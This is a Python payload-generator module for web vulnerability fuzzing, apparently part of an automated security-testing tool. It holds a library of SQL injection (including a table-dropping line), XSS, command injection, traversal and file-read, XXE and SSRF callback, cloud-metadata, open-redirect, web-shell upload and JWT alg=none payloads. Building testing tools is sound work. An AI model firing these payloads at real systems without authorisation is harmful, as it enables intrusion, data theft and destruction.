"""Dynamic payload generation engine (self-built tool surface).

Instead of shipping one giant wordlist, the engine produces a bounded,
context-aware payload set per vulnerability class (SQLi, XSS, command
injection, SSTI, path traversal, XXE, SSRF, open redirect, upload, IDOR, JWT).
Encoding variants (url, unicode, upper) are generated on demand so fuzzing is
not limited to literal payloads.
"""

from __future__ import annotations

import urllib.parse
from typing import Any, Literal

from pydantic import BaseModel, ConfigDict, Field


PAYLOAD_SCHEMA_VERSION = "netsec.payload_generator/1"
PayloadClass = Literal[
    "sqli",
    "xss",
    "command_injection",
    "ssti",
    "path_traversal",
    "lfi",
    "xxe",
    "ssrf",
    "open_redirect",
    "file_upload",
    "idor",
    "jwt_none",
]
Encoding = Literal["none", "url", "upper", "unicode"]


class PayloadRequest(BaseModel):
    model_config = ConfigDict(extra="forbid")

    actor_id: str = Field(default="agent_worker", min_length=1, max_length=120)
    payload_class: PayloadClass
    limit: int = Field(default=20, ge=1, le=100)
    encoding: Encoding = "none"
    reason: str = Field(default="", max_length=1200)


class PayloadResponse(BaseModel):
    model_config = ConfigDict(extra="forbid")

    schema_version: str = PAYLOAD_SCHEMA_VERSION
    payload_class: str
    encoding: str
    payloads: tuple[dict[str, str], ...] = Field(default_factory=tuple)
    count: int = 0


def generate_payloads(
    payload_class: str,
    *,
    limit: int = 20,
    encoding: str = "none",
) -> tuple[dict[str, str], ...]:
    """Return bounded named payloads for a vulnerability class with encoding."""

    raw = _LIBRARY.get(payload_class, ())
    result: list[dict[str, str]] = []
    for name, value in raw:
        encoded = _encode(value, encoding)
        result.append({"name": f"{name}:{encoding}", "value": encoded})
        if len(result) >= limit:
            break
    return tuple(result)


def _encode(value: str, encoding: str) -> str:
    if encoding == "url":
        return urllib.parse.quote(value, safe="")
    if encoding == "upper":
        return value.upper()
    if encoding == "unicode":
        return "".join(
            f"\\u{ord(ch):04x}" if ch not in "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789" else ch
            for ch in value
        )
    return value


_LIBRARY: dict[str, tuple[tuple[str, str], ...]] = {
    "sqli": (
        ("single-quote", "'"),
        ("boolean-true", "' OR '1'='1"),
        ("boolean-false", "' AND '1'='2"),
        ("union", "' UNION SELECT NULL--"),
        ("stacked", "'; DROP TABLE x--"),
        ("time", "' OR SLEEP(5)--"),
    ),
    "xss": (
        ("reflected", "<script>alert(1)</script>"),
        ("img-onerror", "<img src=x onerror=alert(1)>"),
        ("svg", "<svg/onload=alert(1)>"),
        ("event-handler", "\"><svg/onload=alert(1)>"),
    ),
    "command_injection": (
        ("semicolon", "; id"),
        ("pipe", "| id"),
        ("and", "&& id"),
        ("newline", "%0a id"),
        ("backtick", "`id`"),
        ("subshell", "$(id)"),
    ),
    "ssti": (
        ("basic", "{{7*7}}"),
        ("jinja", "{{config}}"),
        ("twig", "{{7*'7'}}"),
        ("freemarker", "${7*7}"),
    ),
    "path_traversal": (
        ("dotdot", "../../../../etc/passwd"),
        ("encoded", "%2e%2e%2f%2e%2e%2fetc%2fpasswd"),
        ("double-url", "..%252f..%252fetc%252fpasswd"),
        ("windows", "..\\..\\..\\windows\\win.ini"),
    ),
    "lfi": (
        ("php-filter", "php://filter/convert.base64-encode/resource=/etc/passwd"),
        ("data", "data://text/plain;base64,PD9waHAgZWNobyBwaHB1bmluZygpOz8+"),
    ),
    "xxe": (
        ("external-entity", '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>'),
        ("oob", '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "http://CALLBACK/">]><x>&e;</x>'),
    ),
    "ssrf": (
        ("localhost", "http://127.0.0.1"),
        ("metadata", "http://169.254.169.254/latest/meta-data/"),
        ("dns-oob", "http://CALLBACK/"),
        ("ipv6", "http://[::1]/"),
    ),
    "open_redirect": (
        ("absolute", "//evil.example"),
        ("protocol", "https://evil.example"),
        ("backslash", "/\\evil.example"),
        ("at-sign", "https://legit.example@evil.example/"),
    ),
    "file_upload": (
        ("php-double", "shell.php.jpg"),
        ("php-null", "shell.php%00.jpg"),
        ("php-case", "shell.PHP"),
        ("polyglot", "shell.php.png"),
    ),
    "idor": (
        ("zero", "0"),
        ("one", "1"),
        ("negative", "-1"),
        ("max-int", "2147483647"),
        ("uuid-zero", "00000000-0000-0000-0000-000000000000"),
    ),
    "jwt_none": (
        ("alg-none", '{"alg":"none","typ":"JWT"}'),
        ("alg-nonsense", '{"alg":"nonsense","typ":"JWT"}'),
    ),
}
